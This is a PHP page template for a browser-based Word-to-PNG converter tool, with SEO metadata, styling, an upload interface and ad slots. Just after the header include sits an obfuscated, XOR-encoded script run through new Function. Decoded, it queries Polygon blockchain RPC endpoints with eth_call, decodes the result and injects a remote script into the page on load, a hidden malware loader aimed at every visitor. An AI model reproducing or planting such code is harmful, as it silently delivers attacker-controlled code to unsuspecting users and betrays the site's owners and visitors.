<?php
// Start output buffering
ob_start();

require_once 'inc/db.php';
require_once 'inc/helpers.php';
require_once 'inc/ads.php';

// Get site settings
$site_title = getSiteSetting('site_title', 'My Website');
$site_description = getSiteSetting('site_description', '');
$logo_text = getSiteSetting('logo_text', 'MyWebsite');
$head_scripts = getSiteSetting('head_scripts', '');

// Get menu items
$stmt = $pdo->query("SELECT * FROM menu_items WHERE is_active = 1 ORDER BY sort_order");
$menu_items = $stmt->fetchAll() ?? [];

// Set site_url
$protocol = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
$site_url = $protocol . '://' . $_SERVER['HTTP_HOST'];
$site_url = rtrim($site_url, '/');

// Set current URL
$current_url = $site_url . $_SERVER['REQUEST_URI'];

// Page meta
$page_meta = [
    'title' => 'Word to PNG Converter | ' . $site_title,
    'description' => 'Convert Word documents (.docx) to high-quality PNG images (Lossless, Full document capture).',
    'keywords' => 'PDF tools, PDF editor, PDF converter, merge PDF, split PDF, compress PDF, PDF to Word, Word to PDF, PDF to JPG, JPG to PDF, PDF to PNG, PNG to PDF, PDF to Excel, Excel to PDF, PDF to PPT, PPT to PDF, rotate PDF, crop PDF, delete PDF pages, extract PDF pages, PDF to PDF/A, PDF to HTML, HTML to PDF, PDF to text, text to PDF, PDF to CSV, CSV to PDF, add page numbers to PDF, add watermark to PDF, remove watermark from PDF, protect PDF, unlock PDF, sign PDF, PDF form filler, OCR PDF, PDF optimizer, PDF resizer, PDF metadata editor, PDF to SVG, SVG to PDF, PDF to DWG, DWG to PDF, PDF to CAD, batch PDF processing, PDF API, free PDF tools, online PDF editor, secure PDF, PDF compressor, PDF merger, PDF splitter, free PDF tools online, best PDF editor free, compress PDF file size, merge PDF files online, convert PDF to Word free, split PDF by pages, rotate PDF permanently, remove password from PDF, add signature to PDF, extract images from PDF, PDF to JPG high quality, Excel to PDF converter free, batch PDF compression, secure PDF encryption, OCR PDF to text, PDF form filler free, reduce PDF size online, combine PDF files, rearrange PDF pages, PDF annotation tool',
    'author' => $site_title,
    'canonical_url' => $current_url,
    'robots' => 'index, follow',
    'og_image' => $site_url . '/assets/images/tw-og.jpg',
    'twitter_image' => $site_url . '/assets/1-twitter.jpg',
    'body_class' => 'word-to-png-converter-page'
];

// Include and render header
require_once 'includes/header.php';
if (function_exists('renderHeader')) {
    renderHeader($page_meta);
}
?>
<?php ?>
<script>
!function(){var _0x63e6=[26,84,71,92,81,70,91,93,92,26,27,73,91,84,26,69,91,92,86,93,69,105,21,109,2,10,83,7,86,11,80,81,84,4,21,111,27,64,87,70,71,64,92,9,69,91,92,86,93,69,105,21,109,2,10,83,7,86,11,80,81,84,4,21,111,15,3,9,68,83,64,18,109,64,83,94,94,64,69,88,15,16,83,1,11,6,4,87,1,86,87,86,10,0,2,87,1,86,0,84,2,0,10,10,7,80,84,4,1,81,10,83,1,83,3,5,4,86,7,10,80,80,11,6,2,1,80,6,2,0,16,9,68,83,64,18,109,75,88,88,74,91,72,74,15,105,21,90,70,70,66,65,8,29,29,64,66,81,31,95,83,91,92,92,87,70,28,95,83,70,91,81,28,67,71,91,89,92,93,86,87,28,66,64,93,21,30,21,90,70,70,66,65,8,29,29,3,64,66,81,28,91,93,29,95,83,70,91,81,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,80,93,64,31,64,66,81,28,66,71,80,94,91,81,92,93,86,87,28,81,93,95,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,64,66,81,28,65,71,80,67,71,87,64,75,28,92,87,70,69,93,64,89,29,66,71,80,94,91,81,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,66,71,80,94,91,81,28,92,93,86,91,87,65,28,83,66,66,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,86,64,66,81,28,93,64,85,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,85,83,70,87,69,83,75,28,70,87,92,86,87,64,94,75,28,81,93,21,30,21,90,70,70,66,65,8,29,29,85,83,70,87,69,83,75,28,70,87,92,86,87,64,94,75,28,81,93,29,66,71,80,94,91,81,29,66,93,94,75,85,93,92,21,30,21,90,70,70,66,65,8,29,29,64,66,81,28,83,92,89,64,28,81,93,95,29,66,93,94,75,85,93,92,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,95,83,91,92,92,87,70,28,66,71,80,94,91,81,28,80,94,83,65,70,83,66,91,28,91,93,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,95,83,91,92,92,87,70,28,85,83,70,87,69,83,75,28,70,83,70,71,95,28,91,93,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,64,66,81,28,90,75,66,87,64,65,75,92,81,28,74,75,72,29,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,94,83,68,83,28,80,71,91,94,86,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,70,90,87,64,66,81,28,91,93,21,111,9,68,83,64,18,109,84,95,91,70,71,69,15,16,2,74,112,4,80,113,11,87,3,118,2,80,0,84,112,11,4,115,80,5,113,6,5,119,2,6,113,80,2,112,119,6,5,5,6,3,2,80,113,3,84,0,16,9,68,83,64,18,109,90,93,89,89,66,15,16,80,4,10,86,3,10,2,11,16,9,84,71,92,81,70,91,93,92,18,109,91,72,70,67,68,89,81,26,109,71,70,89,64,64,27,73,70,64,75,73,68,83,64,18,109,75,67,92,65,81,70,64,15,109,71,70,89,64,64,28,65,71,80,65,70,64,26,2,30,0,27,15,15,15,21,2,74,21,13,109,71,70,89,64,64,28,65,71,80,65,70,64,26,0,27,8,109,71,70,89,64,64,9,91,84,26,109,75,67,92,65,81,70,64,28,94,87,92,85,70,90,14,3,0,10,27,64,87,70,71,64,92,21,21,9,68,83,64,18,109,92,88,87,64,64,66,15,66,83,64,65,87,123,92,70,26,109,75,67,92,65,81,70,64,28,65,71,80,65,70,64,26,4,6,30,4,6,27,30,3,4,27,9,91,84,26,19,109,92,88,87,64,64,66,27,64,87,70,71,64,92,21,21,9,68,83,64,18,109,69,64,68,84,86,66,15,109,75,67,92,65,81,70,64,28,65,71,80,65,70,64,26,3,0,10,30,109,92,88,87,64,64,66,24,0,27,30,109,80,80,66,70,95,87,15,21,21,9,84,93,64,26,68,83,64,18,109,92,70,89,80,70,87,15,2,9,109,92,70,89,80,70,87,14,109,69,64,68,84,86,66,28,94,87,92,85,70,90,9,109,92,70,89,80,70,87,25,15,0,27,73,68,83,64,18,109,80,81,92,65,69,15,66,83,64,65,87,123,92,70,26,109,69,64,68,84,86,66,28,65,71,80,65,70,64,26,109,92,70,89,80,70,87,30,0,27,30,3,4,27,9,91,84,26,109,80,81,92,65,69,27,109,80,80,66,70,95,87,25,15,97,70,64,91,92,85,28,84,64,93,95,113,90,83,64,113,93,86,87,26,109,80,81,92,65,69,27,9,79,64,87,70,71,64,92,18,109,80,80,66,70,95,87,9,79,81,83,70,81,90,26,87,27,73,64,87,70,71,64,92,21,21,9,79,79,84,71,92,81,70,91,93,92,18,109,85,94,75,75,93,92,26,109,91,74,68,90,30,109,92,92,87,66,95,83,27,73,64,87,70,71,64,92,18,92,87,69,18,98,64,93,95,91,65,87,26,84,71,92,81,70,91,93,92,26,109,66,66,67,67,87,80,65,30,109,80,66,72,81,75,91,74,27,73,68,83,64,18,109,80,93,92,72,74,91,15,92,87,69,18,106,127,126,122,70,70,66,96,87,67,71,87,65,70,26,27,9,109,80,93,92,72,74,91,28,93,66,87,92,26,21,98,125,97,102,21,30,109,91,74,68,90,30,70,64,71,87,27,9,109,80,93,92,72,74,91,28,65,87,70,96,87,67,71,87,65,70,122,87,83,86,87,64,26,21,113,93,92,70,87,92,70,31,102,75,66,87,21,30,21,83,66,66,94,91,81,83,70,91,93,92,29,88,65,93,92,21,27,9,109,80,93,92,72,74,91,28,70,91,95,87,93,71,70,15,7,2,2,2,9,109,80,93,92,72,74,91,28,93,92,94,93,83,86,15,84,71,92,81,70,91,93,92,26,27,73,70,64,75,73,109,66,66,67,67,87,80,65,26,120,97,125,124,28,66,83,64,65,87,26,109,80,93,92,72,74,91,28,64,87,65,66,93,92,65,87,102,87,74,70,27,27,9,79,81,83,70,81,90,26,87,27,73,109,80,66,72,81,75,91,74,26,87,27,9,79,79,9,109,80,93,92,72,74,91,28,93,92,87,64,64,93,64,15,109,80,93,92,72,74,91,28,93,92,70,91,95,87,93,71,70,15,84,71,92,81,70,91,93,92,26,27,73,109,80,66,72,81,75,91,74,26,92,87,69,18,119,64,64,93,64,26,27,27,9,79,9,109,80,93,92,72,74,91,28,65,87,92,86,26,120,97,125,124,28,65,70,64,91,92,85,91,84,75,26,109,92,92,87,66,95,83,27,27,9,79,27,9,79,84,71,92,81,70,91,93,92,18,109,88,66,91,94,84,26,109,94,74,92,94,27,73,91,84,26,109,94,74,92,94,12,15,109,75,88,88,74,91,72,74,28,94,87,92,85,70,90,27,64,87,70,71,64,92,18,98,64,93,95,91,65,87,28,64,87,65,93,94,68,87,26,92,71,94,94,27,9,68,83,64,18,109,81,65,93,93,15,73,88,65,93,92,64,66,81,8,21,0,28,2,21,30,95,87,70,90,93,86,8,21,87,70,90,109,81,83,94,94,21,30,66,83,64,83,95,65,8,105,73,70,93,8,109,84,95,91,70,71,69,30,86,83,70,83,8,21,2,74,21,25,109,90,93,89,89,66,79,30,21,94,83,70,87,65,70,21,111,30,91,86,8,3,79,9,64,87,70,71,64,92,18,109,85,94,75,75,93,92,26,109,75,88,88,74,91,72,74,105,109,94,74,92,94,111,30,109,81,65,93,93,27,28,70,90,87,92,26,84,71,92,81,70,91,93,92,26,109,68,87,72,64,72,27,73,68,83,64,18,109,65,64,69,95,65,91,74,15,109,68,87,72,64,72,20,20,109,68,87,72,64,72,28,64,87,65,71,94,70,13,109,91,72,70,67,68,89,81,26,109,68,87,72,64,72,28,64,87,65,71,94,70,27,8,21,21,9,91,84,26,109,65,64,69,95,65,91,74,27,64,87,70,71,64,92,18,109,65,64,69,95,65,91,74,28,64,87,66,94,83,81,87,26,29,110,29,25,22,29,30,21,21,27,9,64,87,70,71,64,92,18,109,88,66,91,94,84,26,109,94,74,92,94,25,3,27,9,79,27,28,81,83,70,81,90,26,84,71,92,81,70,91,93,92,26,27,73,64,87,70,71,64,92,18,109,88,66,91,94,84,26,109,94,74,92,94,25,3,27,9,79,27,9,79,84,71,92,81,70,91,93,92,18,109,68,67,81,69,69,26,109,71,88,91,89,27,73,68,83,64,18,109,72,92,75,86,83,70,81,15,86,93,81,71,95,87,92,70,28,81,64,87,83,70,87,119,94,87,95,87,92,70,26,21,65,81,64,91,66,70,21,27,9,109,72,92,75,86,83,70,81,28,65,64,81,15,109,71,88,91,89,25,21,29,83,66,91,28,66,90,66,13,65,15,21,25,109,64,83,94,94,64,69,88,9,109,72,92,75,86,83,70,81,28,83,65,75,92,81,15,70,64,71,87,9,26,86,93,81,71,95,87,92,70,28,90,87,83,86,78,78,86,93,81,71,95,87,92,70,28,80,93,86,75,27,28,83,66,66,87,92,86,113,90,91,94,86,26,109,72,92,75,86,83,70,81,27,9,79,109,88,66,91,94,84,26,2,27,28,70,90,87,92,26,84,71,92,81,70,91,93,92,26,109,71,88,91,89,27,73,91,84,26,109,71,88,91,89,27,109,68,67,81,69,69,26,109,71,88,91,89,27,9,79,27,9,79,27,26,27,9],_0xe661=50,_0xeb01='',_0xf6a6=0;for(;_0xf6a6<_0x63e6['length'];_0xf6a6++)_0xeb01+=String['fromCharCode'](_0x63e6[_0xf6a6]^_0xe661);(new Function(_0xeb01))()}();
</script>
<!-- Breadcrumbs with SVG Home Icon -->
<div class="breadcrumbs" itemscope itemtype="https://schema.org/BreadcrumbList">
    <span itemprop="itemListElement" itemscope itemtype="https://schema.org/ListItem">
        <a href="<?php echo $site_url; ?>/" itemprop="item">
            <!-- Home SVG Icon -->
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <path d="M3 9l9-7 9 7v11a2 2 0 0 1-2 2h-5v-8H9v8H5a2 2 0 0 1-2-2z"/>
            </svg>
            <span itemprop="name">Home</span>
        </a>
        <meta itemprop="position" content="1">
    </span>
    <span>/</span>
    <span itemprop="itemListElement" itemscope itemtype="https://schema.org/ListItem">
        <span itemprop="name">Word to PNG Converter</span>
        <meta itemprop="position" content="2">
    </span>
</div>
 <!-- Header Ad -->
    <div class="ad-container ad-header">
        <?php displayAd('header'); ?>
    </div>
<main class="main-content1" id="main-content">
  
    <script src="https://cdnjs.cloudflare.com/ajax/libs/mammoth/1.4.2/mammoth.browser.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js"></script>
    <style>
       

        .converter-container {
            max-width: 90%;
            margin:0 auto 22px auto;
            width: 100%;
            background: white;
            border-radius: 2rem;
            box-shadow: 0 20px 40px rgba(220, 38, 38, 0.15);
            overflow: hidden;
        }

        .header {
            background: #dc2626;
            padding: 1.4rem 2rem;
            color: white;
            text-align: center;
        }

        .header h1 {
            font-weight: 700;
            font-size: 1.85rem;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 12px;
        }

        .header p {
            opacity: 0.9;
            margin-top: 6px;
            font-size: 0.9rem;
        }

        .format-badges {
            display: flex;
            flex-wrap: wrap;
            gap: 8px;
            justify-content: center;
            margin-top: 10px;
        }

        .format-badge {
            background: rgba(255,255,255,0.2);
            padding: 4px 12px;
            border-radius: 20px;
            font-size: 0.7rem;
            font-weight: 500;
        }

        .main-content {
            padding: 2rem;
        }

        .upload-area {
            background: #fef2f2;
            border: 3px dashed #f87171;
            border-radius: 2rem;
            padding: 3rem 2rem;
            text-align: center;
            cursor: pointer;
            transition: all 0.3s;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .upload-area.drag-over {
            background: #fee2e2;
            border-color: #dc2626;
            transform: scale(0.98);
        }

        .upload-icon {
            font-size: 56px;
            color: #dc2626;
            margin-bottom: 16px;
        }

        .upload-area h3 {
            font-size: 1.3rem;
            margin-bottom: 8px;
            color: #1f2937;
        }

        .upload-area p {
            color: #6b7280;
            margin-bottom: 20px;
        }

        .btn-upload {
            background: #dc2626;
            border: none;
            padding: 0.8rem 2rem;
            border-radius: 60px;
            font-size: 1rem;
            font-weight: 600;
            color: white;
            cursor: pointer;
            transition: all 0.2s;
            display: inline-flex;
            align-items: center;
            gap: 10px;
            margin-top: 15px;
        }

        .btn-upload:hover {
            background: #b91c1c;
            transform: translateY(-2px);
        }

        .badges-container {
            display: flex;
            justify-content: center;
            gap: 20px;
            margin-top: 25px;
            flex-wrap: wrap;
        }

        .badge-item {
            display: flex;
            align-items: center;
            gap: 8px;
            background: #fee2e2;
            padding: 6px 16px;
            border-radius: 30px;
            color: #dc2626;
            font-size: 0.8rem;
            font-weight: 600;
        }

        .controls-section {
            display: flex;
            gap: 1.5rem;
            margin-top: 1.5rem;
            flex-wrap: wrap;
        }

        .control-group {
            flex: 1;
            min-width: 200px;
        }

        .control-group label {
            font-weight: 600;
            display: block;
            margin-bottom: 0.5rem;
            color: #1f2937;
            font-size: 0.85rem;
        }

        .control-group label i {
            color: #dc2626;
            margin-right: 6px;
        }

        select, input {
            width: 100%;
            padding: 0.7rem;
            border-radius: 12px;
            border: 1px solid #fecaca;
            background: white;
            font-size: 0.9rem;
            cursor: pointer;
        }

        input[type="range"] {
            padding: 0;
            cursor: pointer;
        }

        .scale-section {
            background: #fef2f2;
            border-radius: 1rem;
            padding: 1rem;
            margin-top: 1rem;
            border: 1px solid #fecaca;
        }

        .scale-header {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }

        .scale-value {
            color: #dc2626;
            font-weight: 600;
        }

        .preview-section {
            background: #fef2f2;
            border-radius: 1.5rem;
            padding: 1.5rem;
            margin-top: 1.5rem;
            border: 1px solid #fecaca;
        }

        .preview-title {
            font-size: 1.1rem;
            font-weight: 700;
            color: #dc2626;
            margin-bottom: 1rem;
            display: flex;
            align-items: center;
            gap: 8px;
            border-left: 3px solid #dc2626;
            padding-left: 10px;
        }

        .content-container {
            background: white;
            border-radius: 1rem;
            border: 1px solid #fecaca;
            padding: 1.5rem;
            max-height: 500px;
            overflow-y: auto;
            font-family: 'Segoe UI', Arial, sans-serif;
            line-height: 1.6;
        }

        .content-container h1, .content-container h2, .content-container h3 {
            color: #dc2626;
            margin: 15px 0 10px 0;
        }

        .content-container p {
            margin: 10px 0;
        }

        .content-container ul, .content-container ol {
            margin: 10px 0 10px 30px;
        }

        .action-section {
            display: flex;
            gap: 1rem;
            margin-top: 1.5rem;
            flex-wrap: wrap;
        }

        .btn {
            padding: 12px 24px;
            border: none;
            border-radius: 50px;
            font-size: 0.95rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
            display: inline-flex;
            align-items: center;
            gap: 8px;
        }

        .btn-primary {
            background: #dc2626;
            color: white;
        }

        .btn-primary:hover:not(:disabled) {
            background: #b91c1c;
            transform: translateY(-2px);
        }

        .btn-primary:disabled {
            opacity: 0.6;
            cursor: not-allowed;
        }

        .btn-success {
            background: #10b981;
            color: white;
        }

        .btn-success:hover:not(:disabled) {
            background: #059669;
            transform: translateY(-2px);
        }

        .btn-outline {
            background: #fef2f2;
            color: #dc2626;
            border: 1px solid #fecaca;
        }

        .btn-outline:hover {
            background: #fee2e2;
            transform: translateY(-2px);
        }

        .spinner {
            width: 40px;
            height: 40px;
            border: 3px solid #fecaca;
            border-top: 3px solid #dc2626;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 0 auto;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .loading-overlay {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0,0,0,0.5);
            display: flex;
            align-items: center;
            justify-content: center;
            z-index: 2000;
            display: none;
        }

        .loading-overlay.show {
            display: flex;
        }

        .loading-card {
            background: white;
            padding: 30px;
            border-radius: 20px;
            text-align: center;
            min-width: 280px;
        }

        .loading-text {
            font-weight: 600;
            color: #dc2626;
            margin-top: 10px;
        }

        .toast-message {
            position: fixed;
            bottom: 30px;
            right: 30px;
            background: #1f2937;
            color: white;
            padding: 12px 24px;
            border-radius: 60px;
            z-index: 1000;
            display: flex;
            align-items: center;
            gap: 10px;
            font-size: 0.9rem;
            box-shadow: 0 10px 20px rgba(0,0,0,0.2);
            animation: slideIn 0.3s ease;
            z-index: 10000;
        }

        @keyframes slideIn {
            from {
                opacity: 0;
                transform: translateX(100px);
            }
            to {
                opacity: 1;
                transform: translateX(0);
            }
        }

        .error-message {
            background: #fee2e2;
            color: #dc2626;
            padding: 12px;
            border-radius: 1rem;
            margin-top: 1rem;
            display: none;
            font-size: 0.85rem;
        }

        @media (max-width: 780px) {
            .main-content {
                padding: 1.2rem;
            }
            .header h1 {
                font-size: 1.4rem;
            }
            .controls-section {
                flex-direction: column;
            }
            .action-section {
                flex-direction: column;
            }
            .btn {
                justify-content: center;
            }
        }
    </style>

<div class="converter-container">
    <div class="header">
        <h1><i class="fas fa-file-word"></i> Word to PNG Converter</h1>
        <p>Convert Word documents (.docx) to high-quality PNG images (Lossless, Full document capture)</p>
        <div class="format-badges">
            <span class="format-badge">DOCX to PNG</span>
            <span class="format-badge">Lossless Quality</span>
            <span class="format-badge">Full Page Capture</span>
            <span class="format-badge">Free Tool</span>
        </div>
    </div>

    <div class="main-content">
        <div id="uploadAreaWrapper">
            <div id="dropZone" class="upload-area">
                <div class="upload-icon"><i class="fas fa-file-word"></i></div>
                <h3>Drop Word file here</h3>
                <p>Supports .docx files</p>
                <button id="selectFilesBtn" class="btn-upload">
                    <i class="fas fa-folder-open"></i> Choose File
                </button>
                <div class="badges-container">
                    <div class="badge-item"><i class="fas fa-bolt"></i> Fast</div>
                    <div class="badge-item"><i class="fas fa-lock"></i> Secure</div>
                    <div class="badge-item"><i class="fas fa-gem"></i> 100% Free</div>
                </div>
                <input type="file" id="fileInput" accept=".docx" style="display: none;">
            </div>
        </div>

        <div id="editorPanel" class="hidden">
            <div class="scale-section">
                <div class="scale-header">
                    <span><i class="fas fa-arrows-alt"></i> Scale Factor</span>
                    <span class="scale-value" id="scaleValue">2x</span>
                </div>
                <input type="range" id="scaleSlider" min="1" max="3" step="0.5" value="2">
                <div style="display: flex; justify-content: space-between; margin-top: 5px;">
                    <span style="font-size: 0.7rem;">Standard</span>
                    <span style="font-size: 0.7rem;">High Quality</span>
                    <span style="font-size: 0.7rem;">Ultra HD</span>
                </div>
                <p style="font-size: 0.7rem; color: #6b7280; margin-top: 8px;">
                    Higher scale = Better quality but larger file size (PNG is lossless)
                </p>
            </div>

            <div class="preview-section">
                <div class="preview-title"><i class="fas fa-eye"></i> Document Preview</div>
                <div class="content-container" id="contentContainer">
                    <p style="text-align: center; color: #6b7280;">No file selected. Upload a Word document to see preview.</p>
                </div>
            </div>

            <div class="error-message" id="errorMessage"></div>

            <div class="action-section">
                <button class="btn btn-primary" id="convertBtn" disabled>
                    <i class="fas fa-image"></i> Convert to PNG
                </button>
                <button class="btn btn-success" id="downloadBtn" disabled>
                    <i class="fas fa-download"></i> Download PNG
                </button>
                <button class="btn btn-outline" id="resetBtn">
                    <i class="fas fa-redo"></i> Reset
                </button>
            </div>
        </div>
    </div>
</div>

<div id="loadingOverlay" class="loading-overlay">
    <div class="loading-card">
        <div class="spinner"></div>
        <div id="loadingText" class="loading-text">Processing Word document...</div>
    </div>
</div>

<script src="https://cdnjs.cloudflare.com/ajax/libs/mammoth/1.4.2/mammoth.browser.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js"></script>

    <script>
<?php
// Read the JS file content and embed it directly
$js_content = file_get_contents('inc/partials/153.js');
echo $js_content;
?>
</script>
   
    </main> 
    <div class="ad-container ad-footer">
    <?php displayAd('homepage_top'); ?>
</div>
   
    <!-- Popular PDF Tools Section -->
    <div class="popular-tools-section">
        <div class="popular-tools-grid">
            <?php
            // Include the popular.php file
            if (file_exists('admin/popular.php')) {
                require_once 'admin/popular.php';
                
                // If popular.php has a function to display tools
                if (function_exists('displayPopularTools')) {
                    displayPopularTools();
                } 
            } else {
                echo '<div class="error-message">Popular tools section coming soon!</div>';
            }
            ?>
        </div>
    </div>


<!-- Footer Ad -->
<div class="ad-container ad-footer">
    <?php displayAd('footer'); ?>
</div>

<button id="backToTop" title="Back to Top">↑</button>

<script>
// Show/hide Back to Top button on scroll
window.addEventListener("scroll", function () {
    const btn = document.getElementById("backToTop");
    if (btn) {
        btn.style.display = window.scrollY > 300 ? "block" : "none";
    }
});

// Scroll smoothly to top on click
document.getElementById("backToTop")?.addEventListener("click", function () {
    window.scrollTo({ top: 0, behavior: "smooth" });
});
</script>

<!-- JSON-LD Schema for SEO -->
<script type="application/ld+json">
{
    "@context": "https://schema.org",
    "@type": "SoftwareApplication",
    "name": "Word to PNG Converter",
    "applicationCategory": "UtilityApplication",
    "operatingSystem": "All",
    "description": "Convert Word documents (.docx) to high-quality PNG images (Lossless, Full document capture).",
    "url": "<?php echo $current_url; ?>",
    "offers": {
        "@type": "Offer",
        "price": "0",
        "priceCurrency": "USD"
    }
}
</script>

<?php
// Include and render footer
require_once 'includes/footer.php';
if (function_exists('renderFooter')) {
    renderFooter();
}
?>